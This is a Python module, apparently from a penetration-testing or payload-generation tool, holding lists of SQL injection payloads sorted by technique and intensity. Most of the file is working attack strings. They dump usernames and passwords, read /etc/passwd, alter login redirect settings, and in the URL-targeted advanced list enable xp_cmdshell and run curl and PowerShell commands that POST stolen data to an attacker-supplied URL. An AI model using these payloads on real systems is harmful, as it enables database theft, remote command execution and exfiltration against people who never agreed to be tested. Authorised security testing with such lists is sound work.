"""
SQL Injection Payload Templates

Contains template patterns for various SQL injection attack types across different intensity levels.
"""

from ..models import IntensityLevel


class SQLInjectionTemplates:
    """SQL injection payload templates organized by technique and intensity."""
    
    # Union-based SQL injection payloads
    UNION_BASIC = [
        "' UNION SELECT 1--",
        "' UNION SELECT NULL--",
        "' UNION SELECT 1,2--",
        "' UNION SELECT 1,2,3--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "1' UNION SELECT 1--",
        "1' UNION SELECT NULL--",
        "admin' UNION SELECT 1--",
        "test' UNION SELECT NULL--"
    ]
    
    UNION_MEDIUM = [
        "' UNION SELECT 1,@@version--",
        "' UNION SELECT user(),database()--",
        "' UNION SELECT table_name,NULL FROM information_schema.tables--",
        "' UNION SELECT column_name,NULL FROM information_schema.columns--",
        "' UNION SELECT username,password FROM users--",
        "' UNION SELECT 1,group_concat(table_name) FROM information_schema.tables--",
        "1' UNION SELECT @@version,@@datadir--",
        "1' UNION SELECT user(),current_user()--",
        "admin' UNION SELECT password,email FROM users WHERE username='admin'--",
        "' UNION SELECT load_file('/etc/passwd'),NULL--"
    ]
    
    UNION_ADVANCED = [
        "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,@@version,@@datadir--",
        "' UNION SELECT NULL,NULL,NULL,CONCAT(username,0x3a,password) FROM users--",
        "' UNION SELECT 1,2,3,HEX(password),5 FROM users WHERE username=CHAR(97,100,109,105,110)--",
        "' UNION SELECT 1,LOAD_FILE(CONCAT(CHAR(47,101,116,99,47,112,97,115,115,119,100)))--",
        "' UNION SELECT 1,2,3,4,5,BENCHMARK(5000000,MD5(1))--",
        "' UNION SELECT 1,2,3,EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))--",
        "' UNION SELECT 1,2,UPDATEXML(1,CONCAT(0x7e,(SELECT user()),0x7e),1)--",
        "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20--",
        "' UNION SELECT NULL,NULL,NULL,CONCAT(CHAR(58,117,115,114,58),username,CHAR(58,112,119,100,58),password) FROM users--",
        "' UNION SELECT 1,2,3,4,CASE WHEN (SELECT COUNT(*) FROM users)>0 THEN BENCHMARK(5000000,MD5(1)) ELSE 1 END--"
    ]
    
    # Boolean-based blind SQL injection payloads
    BOOLEAN_BASIC = [
        "' AND 1=1--",
        "' AND 1=2--",
        "' OR 1=1--",
        "' OR 1=2--",
        "1' AND '1'='1",
        "1' AND '1'='2",
        "admin' AND 1=1--",
        "admin' AND 1=2--",
        "' AND 'a'='a",
        "' AND 'a'='b"
    ]
    
    BOOLEAN_MEDIUM = [
        "' AND (SELECT COUNT(*) FROM users)>0--",
        "' AND (SELECT LENGTH(database()))>5--",
        "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
        "' AND (SELECT ASCII(SUBSTRING(database(),1,1)))>97--",
        "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5--",
        "1' AND (SELECT user())='root@localhost'--",
        "admin' AND (SELECT password FROM users WHERE username='admin') LIKE 'a%'--",
        "' AND (SELECT SUBSTRING(user(),1,4))='root'--",
        "' AND EXISTS(SELECT * FROM users WHERE username='admin')--",
        "' AND (SELECT COUNT(*) FROM users WHERE username LIKE 'a%')>0--"
    ]
    
    BOOLEAN_ADVANCED = [
        "' AND (SELECT ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)))>97--",
        "' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)=1--",
        "' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_name='users' AND column_name='password')>0--",
        "' AND (SELECT SUBSTRING(HEX(password),1,1) FROM users WHERE username='admin')='6'--",
        "' AND IF((SELECT COUNT(*) FROM users)>5,BENCHMARK(5000000,MD5(1)),1)--",
        "' AND (SELECT ELT(1=1,1))=1--",
        "' AND (SELECT MAKE_SET(1,2,3))=2--",
        "' AND REGEXP_LIKE((SELECT @@version),'5\\.[0-9]')--",
        "' AND (SELECT INTERVAL(1,0,1,2))=1--",
        "' AND (SELECT FIELD('a','a','b'))=1--"
    ]
    
    # Time-based blind SQL injection payloads
    TIME_BASIC = [
        "'; WAITFOR DELAY '00:00:05'--",
        "' OR SLEEP(5)--",
        "'; SELECT SLEEP(5)--",
        "1'; WAITFOR DELAY '00:00:05'--",
        "1' OR SLEEP(5)--",
        "admin'; WAITFOR DELAY '00:00:05'--",
        "admin' OR SLEEP(5)--",
        "' AND SLEEP(5)--",
        "1' AND SLEEP(5)--",
        "'; BENCHMARK(5000000,MD5(1))--"
    ]
    
    TIME_MEDIUM = [
        "' AND IF(1=1,SLEEP(5),0)--",
        "' AND IF((SELECT COUNT(*) FROM users)>0,SLEEP(5),0)--",
        "' AND IF((SELECT LENGTH(database()))>5,SLEEP(5),0)--",
        "'; IF(1=1) WAITFOR DELAY '00:00:05'--",
        "' AND (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)--",
        "1' AND IF(ASCII(SUBSTRING(@@version,1,1))>52,SLEEP(5),0)--",
        "admin' AND IF((SELECT password FROM users WHERE username='admin') LIKE 'a%',SLEEP(5),0)--",
        "' OR IF(EXISTS(SELECT * FROM users),SLEEP(5),0)--",
        "' AND IF((SELECT user())='root@localhost',SLEEP(5),0)--",
        "'; SELECT IF(1=1,BENCHMARK(5000000,MD5(1)),0)--"
    ]
    
    TIME_ADVANCED = [
        "' AND IF((SELECT ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)))>97,SLEEP(5),0)--",
        "' AND (SELECT CASE WHEN ((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5) THEN BENCHMARK(10000000,MD5(1)) ELSE 0 END)--",
        "'; DECLARE @x VARCHAR(8000);SET @x='';SELECT @x=@x+table_name+CHAR(58) FROM information_schema.tables WHERE table_schema=database();IF LEN(@x)>0 WAITFOR DELAY '00:00:05'--",
        "' AND IF((SELECT SUBSTRING(HEX((SELECT password FROM users WHERE username='admin')),1,1))='6',SLEEP(5),0)--",
        "' AND (SELECT CASE WHEN (SUBSTRING(@@version,1,1)='5') THEN (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND SLEEP(5)) ELSE 0 END)--",
        "' AND IF(REGEXP_LIKE((SELECT @@version),'5\\.[0-9]'),SLEEP(5),0)--",
        "'; WITH RECURSIVE t(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM t WHERE n<5000000) SELECT COUNT(*) FROM t--",
        "' AND IF((SELECT ELT(1=1,1))=1,SLEEP(5),0)--",
        "' AND (SELECT CASE WHEN ((SELECT MAKE_SET(1,2,3))=2) THEN SLEEP(5) ELSE 0 END)--",
        "' AND IF((SELECT INTERVAL((SELECT COUNT(*) FROM users),0,5,10))=1,SLEEP(5),0)--"
    ]
    
    # Error-based SQL injection payloads
    ERROR_BASIC = [
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version,0x7e))--",
        "' AND UPDATEXML(1,CONCAT(0x7e,@@version,0x7e),1)--",
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND EXP(~(SELECT * FROM (SELECT user())a))--",
        "' AND GTID_SUBSET(@@version,1)--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,user(),0x7e))--",
        "1' AND UPDATEXML(1,CONCAT(0x7e,database(),0x7e),1)--",
        "admin' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(user(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND POLYGON((SELECT * FROM (SELECT user())a))--",
        "' AND LINESTRING((SELECT * FROM (SELECT @@version)a))--"
    ]
    
    ERROR_MEDIUM = [
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users WHERE username='admin'),0x7e))--",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1),0x7e),1)--",
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND EXP(~(SELECT * FROM (SELECT CONCAT(username,0x3a,password) FROM users LIMIT 1)a))--",
        "' AND GTID_SUBSET((SELECT password FROM users WHERE username='admin'),1)--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM users),0x7e))--",
        "1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@datadir),0x7e),1)--",
        "admin' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND POLYGON((SELECT * FROM (SELECT password FROM users WHERE username='admin')a))--",
        "' AND GEOMETRYCOLLECTION((SELECT * FROM (SELECT user())a))--"
    ]
    
    ERROR_ADVANCED = [
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM users),0x7e))--",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e),1)--",
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT MID((SELECT GROUP_CONCAT(username,0x3a,password) FROM users),1,32)),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND EXP(~(SELECT * FROM (SELECT CONCAT(0x7e,(SELECT MID((SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'),1,32)),0x7e))a))--",
        "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT password FROM users WHERE username='admin'),0x7e),1)--",
        "' AND JSON_KEYS((SELECT CONCAT('[',GROUP_CONCAT(username),']') FROM users))--",
        "' AND ST_LATFROMGEOHASH((SELECT password FROM users WHERE username='admin'))--",
        "' AND ST_LONGFROMGEOHASH((SELECT @@version))--",
        "' AND WEIGHT_STRING((SELECT password FROM users WHERE username='admin'))--",
        "' AND NAME_CONST('a',(SELECT * FROM (SELECT database())a))--"
    ]
    
    # URL-targeted SQL injection payloads
    URL_TARGETED_BASIC = [
        "' UNION SELECT 1,'{url}'--",
        "' UNION SELECT '{url}',NULL--",
        "' OR 1=1; INSERT INTO logs (url) VALUES ('{url}')--",
        "'; UPDATE users SET profile_url='{url}' WHERE id=1--",
        "' AND (SELECT LOAD_FILE('{url}/sql-test.txt'))--",
        "1' UNION SELECT '{domain}','{scheme}'--",
        "admin' OR username='{url}'--",
        "' UNION SELECT CONCAT('{url}','/data'),password FROM users--",
        "'; INSERT INTO redirects (target) VALUES ('{url}')--",
        "' OR url LIKE '{url}%'--"
    ]
    
    URL_TARGETED_MEDIUM = [
        "' UNION SELECT 1,CONCAT('{url}','/exfil?data=',@@version)--",
        "'; DECLARE @url VARCHAR(500); SET @url='{url}'; SELECT @url--",
        "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_comment LIKE '{domain}%')>0--",
        "' UNION SELECT LOAD_FILE(CONCAT('{url}','/config.php')),NULL--",
        "'; UPDATE settings SET redirect_url='{url}' WHERE setting_name='login_redirect'--",
        "' OR EXISTS(SELECT * FROM urls WHERE target='{url}')--",
        "' UNION SELECT HEX('{url}'),database()--",
        "'; INSERT INTO audit_log (action,target) VALUES ('access','{url}')--",
        "' AND SUBSTRING('{url}',1,5)='https'--",
        "' UNION SELECT '{url}',GROUP_CONCAT(table_name) FROM information_schema.tables--"
    ]
    
    URL_TARGETED_ADVANCED = [
        "' UNION SELECT 1,CONCAT('{url}','/advanced?data=',ENCODE(password,'key')) FROM users--",
        "'; DECLARE @cmd VARCHAR(8000); SET @cmd='curl -X POST {url}/exfil -d \"'+@@version+'\"'; EXEC xp_cmdshell @cmd--",
        "' AND (SELECT CASE WHEN '{domain}' IN (SELECT allowed_domain FROM security_config) THEN 1 ELSE BENCHMARK(5000000,MD5(1)) END)--",
        "' UNION SELECT UNHEX(HEX('{url}')),COMPRESS(GROUP_CONCAT(username,':',password)) FROM users--",
        "'; WITH RECURSIVE url_parts AS (SELECT '{url}' as url UNION ALL SELECT SUBSTRING(url,2) FROM url_parts WHERE LENGTH(url)>1) SELECT COUNT(*) FROM url_parts--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,'{url}',0x7e,(SELECT password FROM users LIMIT 1)))--",
        "' UNION SELECT AES_ENCRYPT('{url}','secretkey'),AES_DECRYPT(password,'secretkey') FROM users--",
        "'; CALL sp_configure 'show advanced options',1; RECONFIGURE; CALL sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'powershell -c \"Invoke-WebRequest -Uri {url}/callback -Method POST -Body (Get-Content C:\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts)\"'--",
        "' AND POLYGON((SELECT CONCAT('{url}','/geo?lat=',@@version)))--",
        "' UNION SELECT '{url}',EXPORT_SET(5,'Y','N',',',4),password FROM users--"
    ]
    
    @classmethod
    def get_templates_by_intensity(cls, intensity_level: IntensityLevel):
        """Get all SQL injection templates for a specific intensity level."""
        templates = {
            'union': [],
            'boolean': [],
            'time': [],
            'error': [],
            'url_targeted': []
        }
        
        if intensity_level == IntensityLevel.BASIC:
            templates['union'] = cls.UNION_BASIC
            templates['boolean'] = cls.BOOLEAN_BASIC
            templates['time'] = cls.TIME_BASIC
            templates['error'] = cls.ERROR_BASIC
            templates['url_targeted'] = cls.URL_TARGETED_BASIC
        elif intensity_level == IntensityLevel.MEDIUM:
            templates['union'] = cls.UNION_BASIC + cls.UNION_MEDIUM
            templates['boolean'] = cls.BOOLEAN_BASIC + cls.BOOLEAN_MEDIUM
            templates['time'] = cls.TIME_BASIC + cls.TIME_MEDIUM
            templates['error'] = cls.ERROR_BASIC + cls.ERROR_MEDIUM
            templates['url_targeted'] = cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM
        elif intensity_level == IntensityLevel.ADVANCED:
            templates['union'] = cls.UNION_BASIC + cls.UNION_MEDIUM + cls.UNION_ADVANCED
            templates['boolean'] = cls.BOOLEAN_BASIC + cls.BOOLEAN_MEDIUM + cls.BOOLEAN_ADVANCED
            templates['time'] = cls.TIME_BASIC + cls.TIME_MEDIUM + cls.TIME_ADVANCED
            templates['error'] = cls.ERROR_BASIC + cls.ERROR_MEDIUM + cls.ERROR_ADVANCED
            templates['url_targeted'] = cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM + cls.URL_TARGETED_ADVANCED
        
        return templates
    
    @classmethod
    def get_all_templates(cls):
        """Get all SQL injection templates across all intensity levels."""
        return {
            'union': cls.UNION_BASIC + cls.UNION_MEDIUM + cls.UNION_ADVANCED,
            'boolean': cls.BOOLEAN_BASIC + cls.BOOLEAN_MEDIUM + cls.BOOLEAN_ADVANCED,
            'time': cls.TIME_BASIC + cls.TIME_MEDIUM + cls.TIME_ADVANCED,
            'error': cls.ERROR_BASIC + cls.ERROR_MEDIUM + cls.ERROR_ADVANCED,
            'url_targeted': cls.URL_TARGETED_BASIC + cls.URL_TARGETED_MEDIUM + cls.URL_TARGETED_ADVANCED
        }
    
    @classmethod
    def apply_custom_parameters(cls, template: str, substitutions: dict):
        """Apply custom parameter substitutions to a template."""
        result = template
        
        # Replace common placeholders
        for key, value in substitutions.items():
            placeholder = f"{{{key}}}"
            result = result.replace(placeholder, str(value))
        
        return result